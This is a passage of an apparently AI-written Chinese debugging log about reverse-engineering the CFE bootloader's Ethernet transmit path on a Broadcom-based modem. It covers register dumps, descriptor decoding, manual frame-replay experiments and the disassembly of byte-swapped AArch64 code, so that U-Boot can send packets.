# 决定性发现：CFE TX 帧在 core2 SRAM，不走 FPM pool（2026-12-03）

## 一、实验方法

在 CFE 下对 9 个区域各 64 字做发送前后对比：

```
0x82c00000  RNR core0 +0x000
0x82c00100  RNR core0 +0x100
0x82c00600  RNR core0 +0x600
0x82c00800  PD FIFO
0x82c40780  TX DESC RING
0x82c40000  RNR core2 +0x000
0x82d00000  RNR_REGS
0x82d90000  BBH_TX
0x82d99000  SBPM
```

触发方式：`loadb n` 让 CFE 真实发包（ARP + TFTP）。

## 二、最重要的发现：`0x82c40000` 出现完整以太网帧

```
[+00] 00000000 -> 62617c10
[+04] 00000000 -> a1c42d2b
[+08] 00000000 -> d2160f51
[+0c] 00000000 -> 01000608
[+10] 00000000 -> 04060008
[+14] 00000000 -> a1c40200
[+18] 00000000 -> d2160f51
[+1c] 00000000 -> 0101a8c0
[+20] 00000000 -> 62617c10
[+24] 00000000 -> a8c02d2b
[+28] 00000000 -> 04000201
[+2c] 00000000 -> 652dee02
```

### 2.1 按小端还原字节

```
10 7c 61 62 | 2b 2d c4 a1 | 51 0f 16 d2 | 08 06 | 00 01 | 08 00 | 06 04 | 00 02 | c4 a1 51 0f 16 d2 | c0 a8 01 01
```

### 2.2 字段解码

| 偏移 | 字段 | 值 | 说明 |
|---|---|---|---|
| 0-5 | dst MAC | `10:7c:61:62:2b:2d` | **PC 的 MAC** |
| 6-11 | src MAC | `c4:a1:51:0f:16:d2` | **光猫的 MAC** |
| 12-13 | ethertype | `0x0806` | ARP |
| 14-15 | htype | `0x0001` | Ethernet |
| 16-17 | ptype | `0x0800` | IPv4 |
| 18 | hlen | `0x06` | |
| 19 | plen | `0x04` | |
| 20-21 | **op** | **`0x0002`** | **ARP Reply** |
| 22-27 | sha | `c4:a1:51:0f:16:d2` | 光猫 MAC |
| 28-31 | spa | `192.168.1.1` | 光猫 IP |

**这是 CFE 回复 PC 的 ARP 应答，直接构造在 `0x82c40000`。**

## 三、其他区域的联动变化

### 3.1 PD FIFO `0x82c00800`（只有 1 处）

```
[+00] 01000010 -> 01000030
```

### 3.2 TX DESC RING `0x82c40780`（24 处）

```
[+04] 00000000 -> 2a008041
[+08] 00000000 -> 00100014
[+0c] 00000000 -> 00000020
[+14] 00000000 -> 2e009043
[+18] 00000000 -> 00100014
[+1c] 00000000 -> 00000020
[+24] 00000000 -> 2e00a045
...（共 8 条描述符，每条 16 字节）
```

### 3.3 RNR_REGS `0x82d00000`（6 处）

```
[+24] 00000000 -> f1000000
[+28] 00000000 -> 01a00020
[+2c] 00000000 -> 00000c80
[+5c] 00001c1b -> 00001c72    ← PC_STS，Runner 在执行
[+b0] 00002000 -> 0000e000
[+e8] 00400040 -> 00430040
```

### 3.4 无变化的区域

```
RNR core0 +0x000 / +0x100 / +0x600   无变化
BBH_TX 0x82d90000                    无变化
SBPM   0x82d99000                    无变化
```

## 四、关键结论

### 4.1 CFE 的 TX 路径（修正后）

```
1. 帧数据 → 0x82c40000（RNR core2 SRAM，绝对地址）
   不是 FPM pool（0x1e000000 + idx*2048）

2. 描述符 → 0x82c40780（同一 core2 区，偏移 +0x780）

3. 提交 → PD FIFO 0x82c00800 = 0x01000030

4. 不经过 SBPM 分配（0x82d99000 无变化）
   不经过 BBH_TX 配置（0x82d90000 无变化）
```

### 4.2 为什么之前的枚举全部失败

| 我做的 | CFE 实际 | 结果 |
|---|---|---|
| 帧写 FPM `0x1e000000+` | 帧写 `0x82c40000` | **位置错，硬件找不到帧** |
| BN = SBPM 分配值 | 描述符 `ABS` 模式指绝对地址 | **寻址模式错** |
| 只变 `0x82c00800` 值 | `0x01000030` 是正确值 | 但帧位置错，所以无 effect |

### 4.3 描述符的 `ABS` 位

`RDD_BBH_TX_DESCRIPTOR_ABS_WRITE` 在 GEN45 里是 `p+12 bit5`。

原厂 `rdd_cpu_tx_sbpm()` 写 `ABS(0)`（走 BN 寻址），
但 CFE 自己显然用的是 **`ABS=1`（绝对地址）**。

看描述符 `w1 = 0x2a008041`：
- `bits[17:0] = 0x8041` —— 如果 ABS=1，这可能是地址低位？
- `0x8041` 太小，不像地址

更可能：`w2 = 0x00100014` 里的 `[31:14] = 0x40` 和 `data_offset = 20`，
配合 `w0/w1` 组成地址。但 `w0 = 0`。

**待解**：描述符如何指向 `0x82c40000`。

## 五、下一步实验

### 5.1 最小验证

```
# 1. 把 ARP 帧写到 0x82c40000（和 CFE 一样的位置）
mw.l 0x82c40000 0x62617c10    # dst MAC 前4字节
mw.l 0x82c40004 0xa1c42d2b
...（照抄 CFE 的 12 个字）

# 2. 写描述符（照抄 d0）
mw.l 0x82c40780 0x00000000
mw.l 0x82c40784 0x2a008041
mw.l 0x82c40788 0x00100014
mw.l 0x82c4078c 0x00000020

# 3. 提交
mw.l 0x82c00800 0x01000030     # 或 0x01000010

# 4. 观察
md.l 0x82c00180 4              # egress
md.l 0x82c40780 8              # 描述符是否被消费
```

### 5.2 若能发出

则会看到 egress 递增，且 PC 抓包能收到 ARP 应答。

### 5.3 若仍不发

再考虑：
- 描述符的 `ABS` 位需要显式置 1（`p+12 bit5`）
- 或 `w2` 的 `[31:14]` 字段需要改
- 或需要先清 PD FIFO 再写

## 六、辅助命令（已编译进 ub-enum.bin）

`txdesc` / `txread` / `txwake` / `txenum` 已有，但**地址硬编码在 FPM**。
需要改成支持 `0x82c40000` 位置。

## 七、当前镜像

```
tftp/ub-enum.bin  md5=3befdd00b7aeaa2f1a5b3525e6f45dc0
```

---

## 八、补完：CFE 的 TX 是完全正常工作的

### 8.1 net_stats 实测

```
|====================================================================================================|
|Port|   State  |  Phy   |  Bus   | Addr |   Speed   | Duplex | RX dropped | TX packets | RX packets |
| 0  | (*) Up   | EGPHY  | GMII   | 0x01 | 1000 Mbps | Full   | 0000000000 | 0000000770 | 0000000818 |
| 1  |     Down | EGPHY  | GMII   | 0x02 |           |        | 0000000000 | 0000000000 | 0000000000 |
```

- **TX packets = 0x770 = 1904**
- **RX packets = 0x818 = 2072**
- **RX dropped = 0**
- **`Dropped packets from Invalid port 0`** —— 这句是表格后的固定提示文本，
  不是实际丢弃计数（之前误读为错误！）

**CFE 的 TX/RX 完全正常。** 之前把"Invalid port"那句当错误是误判。

### 8.2 发送前后描述符变化（证据链闭合）

```
d0: 2a008041 → 4b008041
```

- `0x2a` = 42 字节（ARP 应答）
- `0x4b` = 75 字节（TFTP 请求）
- **`w1[31:22]` 确实是长度**，每发一个包就更新

```
fifo: 0x01000030 → 0x01000010
```

生产者索引在 `0x10` / `0x30` 之间来回翻转。

### 8.3 PC_STS 印证 Runner 在跑

```
RNR_REGS +0x5c: 00001626 → 00000507
```

`0x82d0005c` = PC_STS，不同时间取到不同值，Runner core 持续执行。

### 8.4 帧缓冲区内容（决定性证据）

`0x82c40000` 处不仅有 ARP 应答，还有 TFTP 请求：

```
10 7c 61 62 | 2b 2d c4 a1 | 51 0f 16 d2 | 08 06 | 00 01 | 08 00 | 06 04 | 00 02
c4 a1 51 0f 16 d2 | c0 a8 01 01                          <- ARP Reply (42B)
10 7c 61 62 | 2b 2d c4 a1 | 51 0f 16 d2 | 08 00 | 45 00 ...  <- IPv4 (75B)
...
6e 75 6d 2e | 62 69 6e 00 | 6f 63 74 65 | 74 00 62 6c    <- "num.bin\0octet\0bl"
```

**这是复用的 TX buffer**，CFE 把每个待发包直接构造在这里。

## 九、为什么我的实现失败

| 我做的 | CFE 实际做的 |
|---|---|
| 帧写 `0x1e000000 + idx*2048`（FPM pool） | 帧写 **`0x82c40000`**（core2 SRAM） |
| 描述符 `w1[17:0]` 填 SBPM 分配的 BN | `w1[17:0] = 0x8041`（固定，不是每包变化） |
| 变 `0x82c00800` 值尝试提交 | CFE 每次发完自动翻转 |
| 观察 `0x82c00180` 当 egress | 不是 egress（全 0） |

**`w1` 的 `0x8041` 在所有 8 条描述符里都递增为 `0x9043/0xa045/...`，
说明它是 buffer 链编号，不是每包固定的地址。**

## 十、下一步：照抄 CFE 的完整流程

### 10.1 需要做的事

```
1. 帧写到 0x82c40000（+ 各自偏移）
2. 描述符环 d0 写成: {0, (len<<22)|0x8041, 0x00100014, 0x20}
3. PD FIFO 写 0x01000010 或 0x01000030
4. 不写 wakeup（CFE 也没写，RNR_REGS 里 0x82d00004 一直是 0）
```

### 10.2 关键疑问

描述符 `w1[17:0] = 0x8041` 固定不变，但 8 条描述符是 `0x8041/0x9043/0xa045/...`。

如果帧都在 `0x82c40000`，那 `0x8041` 到底指什么？
**可能是 buffer descriptor 索引，指向 `0x82c40000 + index*0x40` 之类的内部表。**

需要看 CFE 的 `0x82c40000` 之后是否有描述符表：
```
0x82c40000 + 0x000 ~ 0x0ff   帧数据
0x82c40000 + 0x780 ~          描述符环 0x82c40780
```
两者在同一 4KB 页内，`0x780` 之后可能是 buffer 描述符表。

---

## 十一、手工重放实验：未能发出（2026-12-03 收尾）

### 11.1 实验步骤

在 U-Boot 下用 `mw.l` 手工照抄 CFE 的一切：

```
1. 60 字节 gratuitous ARP 写入 0x82c40000（md.b 验证字节完全正确）
   ff ff ff ff ff ff c4 a1 51 0f 16 d2 08 06 00 01
   08 00 06 04 00 02 c4 a1 51 0f 16 d2 c0 a8 01 01
   ...
2. 描述符 d0 写入 0x82c40780:
   +0  = 0x00000000
   +4  = 0x3c008041     len=60(0x3c) << 22 | 0x8041
   +8  = 0x00100014
   +12 = 0x00000020
3. 翻转 handshake 0x82c00800: 0x01000010 <-> 0x01000030, 共 8 次
4. 也试了 wakeup 0x82d00004 = 1
```

### 11.2 结果：PC 端零响应

```
# 清 ARP 缓存后
arp -a 192.168.1.1  ->  未找到 ARP 项
# 发帧后等 3 秒
arp -a 192.168.1.1  ->  未找到 ARP 项   ← 没收到 gratuitous ARP
```

raw socket 抓 IP 层 25 秒，0 个包。

**手工重放失败。**

### 11.3 说明什么

`0x82c40780` 描述符 + `0x82c00800` 翻转 **不足以触发发送**。

CFE 发包时这三处（帧 / 描述符 / handshake）都会变化，但**变化是结果，不是原因**。
真正触发发送的机制在别处。

### 11.4 对比：CFE 自己发包是成功的

```
清 ARP 缓存 -> ping 192.168.1.1 -> 立刻重新学到 c4-a1-51-0f-16-d2
```

CFE 的 ARP 应答正常，`net_stats` 显示 TX=1904 包。

## 十二、剩余的不确定性

### 12.1 可能的真实触发点

1. **UNIMAC 的 TX 使能/启动寄存器**
   - `net_stats` 的 TX/RX 计数来自 UNIMAC
   - UNIMAC 在 `0x82d94000` 区（BBH_RX）或独立的 UNIMAC 块
   - 之前 dump 的 BBH_RX0-5 结构一致但没找到计数器

2. **描述符环有 producer index 寄存器**
   - 不是 `0x82c00800`（那只是状态镜像）
   - 可能在 `0x82c40000` 区内部偏移

3. **CFE 走的是完全不同的 API 路径**
   - 比如直接操作 UNIMAC 的 DMA 而不经过 Runner
   - `0x82c40000` 只是临时缓冲区

### 12.2 环境阻塞

PVE（`10.0.0.99`）当前不可达（只有 `10.0.0.1`、`10.0.0.150` 在线），
无法在 VM110 上编译新镜像（`txsend4` / `txbdt` 已写好但未编译）。

## 十三、今天的完整成果清单

### 已确认的事实

| 项 | 值 | 验证方式 |
|---|---|---|
| 帧缓冲区位置 | `0x82c40000` | 发送前后 dump 抓到真实 ARP Reply + TFTP 请求 |
| 描述符环 | `0x82c40780`，16B/条，**小端** | `md.b` 字节级验证 |
| 描述符长度字段 | `w1[31:22]` | 42B→`0x2a`，75B→`0x4b` 实测 |
| descriptor w2 | `0x00100014` | 固定 |
| descriptor w3 | `0x20` = BB_ID_TX_LAN | 固定 |
| handshake | `0x82c00800`，`0x01000010`↔`0x01000030` | 每次发送翻转 |
| wakeup | `0x82d00004`，位图，只有 bit[3:0] | 写 1/2/4/8 读回，其余为 0 |
| `0x82c00180` | **不是** egress 计数器（CFE 正常发包时也为 0） | 关键假阴性来源已排除 |
| `0x82c00050`/`0x82c000dc` | 空（rdpa 表，CFE 不用） | |
| PD FIFO entry 表 | `0x82c0063e`，值 0,8,10,18,20,28 | `data_path_6856.c` 最后 6 条 |
| CFE TX 统计 | TX=1904 包，dropped=0 | `net_stats` |
| Runner 状态 | PC_STS 持续变化 | `0x82d0005c` 多次采样 |

### 未解决

- 真正的 TX 触发点（描述符+handshake 不够）
- PVE 不可达，无法编译新镜像

### 代码产物

```
uboot/net_port/drivers/net/bcmbca/xrdp/
  pmc_probe.c            只读 PMC/BPCM 探测 + pwr_up_req 试探
  bcmbca_xrdp_rnr_recover.c  8 核审计 + 三重门禁
  bcmbca_xrdp_pmc_api.h
  xrdp_tx_sbpm.c         GEN45 位域 TX（小端修正后）
  tx_cmd.c               txinfo/txbb/txsend/txsend2
  tx_cmd3.c              txdesc/txread/txwake/txenum
  tx_cmd4.c              txsend4/txbdt（未编译）
```

### 镜像

```
tftp/ub-enum.bin  md5=3befdd00b7aeaa2f1a5b3525e6f45dc0  (含 txdesc/txwake/txenum)
tftp/ub-tx.bin    md5=19ab26ad8190d1b457d6be824a708edb
```

---

## 十四、CFE vs U-Boot 寄存器对比：找到关键差异（2026-12-03 收尾）

### 14.1 决定性差异（RNR_REGS 0x82d00000）

| 地址 | CFE 态（工作） | U-Boot 态（不工作） |
|---|---|---|
| `+0x20` | `00000000` | `00000000` |
| `+0x24` | `31bd0020` | **`90000030`** |
| `+0x28` | `00000fff` | **`12a3001d`** |
| `+0x2c` | `00000000` | `00000ff0` |
| `+0x5c` PC_STS | `00001626`(变化) | `000019b7`(变化) |

**注意我之前的偏移读错了**：`md.l` 一行 4 个字，
`82d00020: 00000000 90000030 12a3001d 00000ff0`
实际是 `+0x20 / +0x24 / +0x28 / +0x2c`。

所以真实差异是 `+0x24`、`+0x28`、`+0x2c` 三个寄存器。

### 14.2 这些寄存器写入无效

实验：在 U-Boot 里用 `mw.l` 尝试恢复 CFE 值：
```
mw.l 0x82d00024 0x31bd0020
mw.l 0x82d00028 0x00000fff
```
读回仍然是 `90000030` / `12a3001d` —— **写入完全无效**。

**说明这些是只读状态寄存器**（可能是 watchdog / stall 计数 / debug 状态）。

### 14.3 BBH_TX 对比

U-Boot 态 `0x82d90000`:
```
+00: 00000001 17301513 00000000 20200001 000001bd 00000000 000301a0 00000000
+20: 000c0780 000c0780 00000c02 0f000000 00000000 00000000 00000000 12047c5e
```
CFE 态（之前记录）完全相同。**BBH_TX 在进入 U-Boot 后没被破坏。**

### 14.4 0x82c40800 之后没有 BD 表

dump `0x82c40800..0x82c40c00` 128 字，几乎全 0：
```
+180: 00000000 01000000 ...
+1a0: 00000000 0f800000 ...
+1e0: 00000000 3f060000 ...
```
只有稀疏几个值。**`0x8041` 不是指向这里的 BD 索引。**

### 14.5 结论

三块关键信息都补齐了，但**都没有直接给出触发点**：

1. `0x82c40800` 之后没有 BD 表 → `0x8041` 的映射不在那里
2. RNR_REGS `+0x24/+0x28/+0x2c` 是只读状态，写入无效
3. BBH_TX 在 U-Boot 态与 CFE 态相同，未被破坏

### 14.6 剩下的可能性

1. `0x8041` 是 **FPM buffer 的 pool/index 编码**（`pool=16, idx=65`），
   但帧在 `0x82c40000`，两者是不同内存区域 —— 需要确认 Runner 到底从哪取帧
2. CFE 的 TX 可能用 **UNIMAC 直接 DMA**，不经过 Runner ring
3. 描述符的 `ABS` 位需要置 1（`p+12 bit5`），但我们写的是 `0x20`（bit5=1！）

   **等等** —— `w3 = 0x00000020` 的 bit5 = 1，这正是 `ABS`！
   而 `0x00100014` 是 w2，`0x20` 是 w3。
   `RDD_BBH_TX_DESCRIPTOR_ABS_WRITE` 是 `p+12 bit5`，`p+12` 就是 w3！
   **`ABS = 1` 已经置位了** —— 描述符告诉 Runner "BN 字段是绝对地址"。

   那 `w1[17:0] = 0x8041` 在 ABS=1 时是绝对地址的低 18 位？
   `0x8041` 太小，不像 `0x82c40000`。
   
   除非地址是 **相对 RNR_MEM base** 的偏移：`0x82c00000 + 0x8041 = 0x82c08041`？
   或者 `0x82c40000 + 0x8041 = 0x82c48041`？——描述符环在 0x82c40780，
   帧在 0x82c40000，`0x8041` 可能是相对偏移的某种编码。

### 14.7 环境已恢复

PVE `10.0.0.99` 已恢复（VM110 用 `qm start 110` 拉起），
`tx_cmd4.c`（`txsend4`/`txbdt`）已编译进 `tftp/ub-s4.bin`（`md5=ba9b857d`）。

因为 U-Boot 自带 `mw.l`/`md.l`，不加载新镜像也能做同样的实验，
所以本次直接用已有 `ub-enum.bin` 完成。

---

## 十五、静态分析收尾：mtd0 结构确认（2026-12-03）

### 15.1 mtd0 真实结构

`mtd0` 开头是 `UBI#` —— 它是 **UBI 容器**，不是裸 CFE 镜像。

UBI 卷布局（488 PEB）：
```
vol 1,2 : layout
vol 10  : cferam.000, PEB4..37 (0x80000-0x4bffff)   <- CFE 代码在这里
vol 0   : rootfs,     PEB38..262 (0x4c0000-...)
```

### 15.2 CFE 代码编码确认（最终）

PEB5/6/7（0xa1000/0xc1000/0xe1000）是 **AArch64 小端指令，每 16 位内部字节交换存储**：

```
解码: w = (b1<<24) | (b0<<16) | (b3<<8) | b2
```

验证：
```
0xc1000 文件字节: 40 b9 00 04  -> 解码 0xb9400400 = ldr w0, [x0, #4]  ✅
0xc1004 文件字节: 00 11 a0 1b  -> 解码 0x11001ba0 = add w0, w29, #6    ✅
```

解码器 `vmwork/tx_dis.py` 的 `word_at()` 是**正确的**。
之前 `0xb0078` 解出错，是因为那里不是代码入口（或对齐全错）。

### 15.3 代码区里没有直接常量

扫描 `0x80000-0xe2000` 找 `movz/movk #0x82c4/0x82c0/0x82d9` —— **0 处**。

原因是 CFE 的地址都通过 **access_log 元组表**间接构造：
格式 `{count, size, offset, base_addr, ...}`，例如：
```
0x12a2f8: 00000001 00000001 00000800 82c00000   -> dest=0x82c00800 (PD FIFO)
0x12a314: 00000004 00000744 82c40000 00000100   -> dest=0x82c40744
```
`0x82c40780`（描述符环）**不在**元组表里——它是运行时填充的。

### 15.4 静态追 TX 函数的结论

- 字符串区 `0xe2000-0xedfff` 是纯 ASCII（可直接读）
- 代码通过 `adrp+add` 引用字符串，但 CFE 是链式加载、运行时重定位
- 代码里所有外设地址都通过元组表间接构造
- 直接静态追到"发一个包的指令序列"成本极高

**判断：静态路线到此投入产出比很低。**

### 15.5 已验证的完整事实清单（最终）

| 项 | 值 | 置信度 |
|---|---|---|
| 帧缓冲 | `0x82c40000`（core2 SRAM） | 高（抓到真实 ARP/TFTP 帧） |
| 描述符环 | `0x82c40780`，16B/条，小端 | 高 |
| 描述符字段 | `w0=0`, `w1=(len<<22)|0x8041`, `w2=0x00100014`, `w3=0x20` | 高 |
| `w3=0x20` 的 bit5 | ABS=1（绝对地址模式） | 中（需确认地址来源） |
| handshake | `0x82c00800` = `0x01000010`/`0x01000030` | 高 |
| wakeup | `0x82d00004`，位图，4 线程 | 高 |
| CFE TX 正常 | TX=1904, dropped=0 | 高 |
| `0x82c00180` | 不是 egress（假阴性源） | 高 |
| 手工重放 | 帧+描述符+handshake+wakeup **不足** | 高（实测） |
| 第4要素 | **未找到** | — |

### 15.6 第4要素的最可能候选

1. **`0x8041` 在 ABS=1 时的完整地址编码**
   - 可能需要配合另一个寄存器给出高 16 位
   - 或 `0x8041` 是相对 `0x82c40000` 的偏移，需写 `0x82c48041`
2. **UNIMAC 直接 DMA**（跳过 Runner ring）
3. **某个尚未发现的 doorbell 寄存器**

### 15.7 环境状态

- PVE `10.0.0.99` 恢复，VM110 running
- `tx_cmd4.c`（txsend4/txbdt）编译进 `tftp/ub-s4.bin`（`md5=ba9b857d`）
- 设备当前在 U-Boot 里（旧镜像 ub-enum.bin）

---

## 十六、第三轮手工重放也失败（2026-12-03 最终）

### 16.1 测试内容

```
1. 帧写 0x82c40000 (60B ARP, md.b 验证正确)
2. 三组描述符:
   T1: w1=0x3c000000 (bn=0)      @0x82c40780
   T2: w1=0x3c008041 (bn=0x8041) @0x82c40780
   T3: w1=0x3c008041 (bn=0x8041) @0x82c40790 (d1槽)
3. 每组: 翻转 handshake 8次 + wakeup 0x82d00004=1
4. PC 端 arp -d 清缓存后查 ARP
```

结果：**T1/T2/T3 全 False**，PC 没收到 ARP。

### 16.2 core2 RNR_REGS 候选全部未映射

```
0x82d00200: 00badadd x8   <- 未映射
0x82d00400: 00badadd x8   <- 未映射
0x82d40000: deadbeaf x8   <- 未映射
0x82d20000: deadbeaf x8   <- 未映射
0x82d10000: deadbeaf x8   <- 未映射
```

**Runner core 的寄存器不在 0x82d00000 偏移区**，只有 0x82d00000 本身（core0）实装。
之前找 core2 wakeup 的假设不成立。

### 16.3 最终判断

三轮手工重放（原始格式/FIFO枚举/BN变体）全部失败，静态分析也确认追代码成本极高。

**第 4 个触发要素仍未找到。**

但已确认的事实都可靠（见 15.5 节清单），特别是：
- CFE 的 TX 完全正常（TX=1904, dropped=0）
- 帧在 0x82c40000
- 描述符格式正确
- 0x82c00180 不是 egress（假阴性源）

### 16.4 建议

U-Boot TX 的剩余工作已经**从"调试"变成"研究"**：
需要找到第 4 个要素（可能是 UNIMAC doorbell、ABS 地址编码、或 CFE 特有的某步）。

而**刷机目标（OpenWrt 原生启动）早已达成**。Linux 侧的网卡驱动可用
（原厂 .ko 已验证能加载），走 Linux 路线配置网络是更务实的选择。

如果用户仍要继续 U-Boot TX，建议：
1. 在 CFE 下用逻辑分析仪/示波器看 TX 时序（硬件手段）
2. 或继续逆向 CFE 代码（需要解 adrp 重定位 + UBI 卷地址映射）
3. 或从 bcmdrivers 开源源码找 CFE 的 TX 实现参考

当前镜像: tftp/ub-s4.bin (md5=ba9b857d, 含 txsend4/txbdt 未验证)

---

## 十七、cferam.000 完整提取与静态逆向尝试（2026-12-03）

### 17.1 UBI 提取成功

写了 `vmwork/extract_ubi.py`，从 mtd0 按 EC(`UBI#`)/VID(`UBI!`) 头筛出各卷，
按 lnum 排序拼接（去 UBI 头，每 PEB 数据 126976 字节）：

```
vol 0  : 225 PEB, 28569600 B -> cferam_vol0.bin  (hsqs squashfs)
vol 1,2: layout
vol 10 : 34 PEB,  4317184 B -> cferam_vol10.bin  (cferam.000, CFE 代码)
```

`cferam_vol10.bin` 开头是 `96856.dtb`（DTB magic @0x1a, totalsize=2905），
字符串偏移：
```
No active ports                  @ 0x5de86
TX packets                       @ 0x5e093
Dropped packets from Invalid port @ 0x5e1ee
CFE version                      @ 0x63058
```

### 17.2 代码编码（最终确认）

cferam 里的 AArch64 指令是 **16 位内部字节交换**存储：
```
解码: w = (b1<<24)|(b0<<16)|(b3<<8)|b2
验证: 0xc1000 (mtd0) = 40 b9 00 04 -> 0xb9400400 = ldr w0,[x0,#4]  ✅
```
`vmwork/tx_dis.py` 的 `word_at()` 正确。

### 17.3 交叉引用尝试全部失败

试了三种方法找字符串的代码交叉引用：

1. **adrp+add 扫描**：82 对 adrp+add，目标页集中在 `0x419000`/`0x41a000`/`0x8000` 等，
   **无一对指向字符串文件页 0x5d000**。
2. **假设常见基址搜指针**：`0x80000000`/`0x80400000`/`0x81000000`/`0x81a00000`/`0xffb00000`
   加字符串偏移，在 cferam 里搜 8 字节指针，**全部 0 命中**。
3. **movz/movk 搜外设基址**：代码区 `0x80000-0xe2000` 里 `movz #0x82c4` 等 **0 处**。

**结论**：CFE 代码既不用 adrp 直接引用字符串，也不用常见基址的指针表，
外设地址通过 access_log 元组表间接构造。静态交叉引用这条路走不通。

### 17.4 唯一有价值的线索（未验证）

`0x17a78-0x17dc0` 有一小段代码反复 adrp 到 `0x419000`/`0x41a000` + `add #0xa80`
（`0x419a80`/`0x41aa80`）——这是同一个函数的循环引用，可能是某个状态/BSS 区。
这段在文件很前面（0x17xxx），靠近 DTB，可能是早期初始化代码。

### 17.5 静态逆向最终判断

经过完整尝试：
- UBI 提取 ✅
- 代码编码破解 ✅
- 字符串定位 ✅
- **交叉引用 / TX 函数定位 ❌ 全部失败**

原因：CFE 是链式加载 + 运行时重定位，字符串/外设都通过间接表访问，
静态反汇编缺少运行时信息（重定位表、加载基址）。

**继续静态追 TX 函数的投入产出比极低，除非：**
1. 拿到 CFE 的符号表/重定位表（符号表字符串在 mtd0 `0x130570`，但格式未解）
2. 或有 CFE 的源码/反编译参考
3. 或上电时用 JTAG 抓运行时内存

### 17.6 给用户的诚实结论

所有已确认事实见 15.5 节。第 4 个 TX 触发要素仍未找到。
U-Boot TX 已完成"能做的静态与动态实验"，剩下的属于深度逆向工程范畴。

---

## 十八、方案 B（活体 DDR 定位 CFE 代码）结果（2026-12-03）

### 18.1 成功确认 CFE RAM 映像在 DDR

写了 `cfefind` 命令在 DDR 里 memcmp 搜索字符串，确认：

```
CFE rodata 在 0x6ad000-0x6adfff 区:
  0x6ad000: "968360BSFF" / "968560XSV21" (板型字符串)
  0x6ada70: "brcm_cfever"
  0x6ada80: "Failed to retrieve boot CFE version from dtb!"
  0x6adab0: "%s: %d.%d.%d-%d.%d"
```

**证明 CFE RAM 映像确实还驻留在 DDR 低区（0x6ad000）。**

### 18.2 重要陷阱：字符串污染

搜索 "TX packets"/"No active ports"/"Dropped packets" 时，
命中的是**我们自己 U-Boot 镜像的字符串**（在 0x11a00000 区，U-Boot rodata），
不是 CFE 的。因为我把这些字符串写进了 cfefind.c 的 needle 表。

**唯一可靠的 CFE 独有字符串是 `brcm_cfever` @ 0x6ada70。**

### 18.3 引用搜索全部失败

对 `brcm_cfever @ 0x6ada70`：
- ADRP+ADD 引用：0
- literal pool 64 位指针：0

说明 CFE 代码**既不用 ADRP+ADD 也不用 literal pool 引用 rodata 字符串**。
可能用 ADR（单条页内），或 CFE 代码区本身是压缩的（0x640000/0x660000 是随机数据，
疑似压缩区），运行时解压后才可执行。

### 18.4 代码区位置不明

扫描 DDR 低区：
```
0x400000-0x630000: 随机数据（疑似压缩的 CFE 代码）
0x640000: e214ee08 3ef28767 ...（随机）
0x660000: c463625f f9d0636d ...（随机）
0x670000+: 字符串 rodata
```

没有找到明显的 AArch64 代码区（无 nop=0xd503201f 密集区）。
推测 CFE 代码是压缩存储、运行时解压到某处执行，静态/内存扫描都难以定位。

### 18.5 方案 B 结论

- ✅ CFE RAM 驻留确认（0x6ad000 rodata）
- ✅ 唯一 CFE 独有字符串定位（brcm_cfever @ 0x6ada70）
- ❌ 引用它的代码定位失败（ADRP+ADD / literal pool / ADR 都不命中）
- ❌ CFE 代码区位置不明（疑似压缩）

**动态定位 CFE 发包代码的投入产出比也已很低。**

### 18.6 镜像

```
tftp/ub-cfe2.bin  md5=f6d6a251a2692317ba4570c205f9f491
```
含 cfefind（CFE 独有字符串 + literal pool 搜索）。

---

## 十九、离线深度分析：编码错误修正 + 正确反汇编（2026-12-03）

### 19.1 关键修正：之前的 swap 公式是错的

用户指出要重新核对编码。用 objdump 权威验证：

```
RAW 文件 0x2000 字节: 03 d5 1f 20
objdump 读 RAW       = 0x201fd503 (undefined)  <- 错
objdump 读半字内交换 = 0x1f2003d5 (fnmadd)    <- 错
正确: nop = 0xd503201f, LE 字节 = 1f 20 03 d5
文件字节 03 d5 | 1f 20 -> 需要换成 1f 20 | 03 d5
```

**正确解码 = 两个 16 位半字交换位置: `out = b2,b3,b0,b1`**（不是半字内字节交换 b1,b0,b3,b2）。

之前 `vmwork/tx_dis.py` 用的 `w=(b1<<24)|(b0<<16)|(b3<<8)|b2` **是错的**，
这就是所有交叉引用 0 命中的真正根因！

### 19.2 分段确认

```
cferam_vol10.bin 4.3MB:
  0x0000-0x5dfff : .text 代码段, swap32(半字换位)解码
  0x5de00-末尾    : .rodata/数据, 直接字节 (字符串 direct 可读)
```

用正确 swap32 解码代码段生成 `cfe_full_fixed.bin`（rodata 保持原样，字符串仍在 0x5de86）。

### 19.3 正确反汇编成功

传到 VM110 用 `aarch64-linux-gnu-objdump -D -b binary -m aarch64` 反汇编，
**得到 104 万行合法 AArch64 反汇编**（`cfe.dis`）。

验证：
- 大量合法 adrp/add/ldr/str 指令
- 找到 `0x82c00000/0x82c40000/0x82c80000/0x82cc0000` 地址表 @ `0x8d094` 等
- 找到 RNR 相关立即数

### 19.4 但字符串交叉引用仍 0 命中

```
grep "adrp.*0x5d000" cfe.dis  -> 0
grep "add.*#0xe86"            -> 0
```

原因：CFE 代码是**位置无关 + 运行时重定位**，objdump 静态反汇编的 adrp 目标
基于文件偏移 0 起始，而实际字符串地址带运行时基址（可能是 0xffb... 或 0x800...）。

adrp 显示的目标页是 `0x408000`/`0x140c000`/`0x209f4000` 等——
这些是"文件偏移 0 基准"下的目标，说明 CFE 链接基址不是 0。

### 19.5 新的可用线索

`cfe.dis` 是正确的反汇编，100 万行。里面：
- `0x8d000` 起是 access_log 的寄存器地址范围表（0x82a80000-0x83500000）
- 找到 `0x82c00000` 等 RNR 基址常量
- 有完整的 bl/adrp/ldr 调用关系

**下一步若继续**：可以在 cfe.dis 里搜 `net_stats` / `cpu_tx_ring_init` 的调用链，
或搜 `0x82d99004`(SBPM) / `0x82c40780` 相关代码，配合 RNR 基址表定位 TX 函数。

### 19.6 环境状态

- PVE `10.0.0.99` 正常，VM110 running
- `vmwork/xref.py`, `vmwork/extract_ubi.py`, `vmwork/find_refs.py` 等分析脚本
- `cfe_full_fixed.bin` (正确解码) 和 `cfe.dis` (104万行反汇编) 在 Windows/PVE

### 19.7 关键结论

这轮终于拿到**正确的反汇编**——之前所有静态分析的 0 命中都是因为 swap 公式错。
现在有了可靠基础，若要继续定位 TX 函数，应该在 cfe.dis 里系统搜索。

---

## 二十、cfe.dis 深度追踪结果（2026-12-03）

### 20.1 关键分段修正

```
cfe_full_fixed.bin:
  0x0-0x5dfff  : 真代码区 (cfe_text.dis, 95602行, 仅3.5% undefined)
  0x5e000-末尾 : 数据/元组表 (被objdump当代码产生大量undefined垃圾)
```

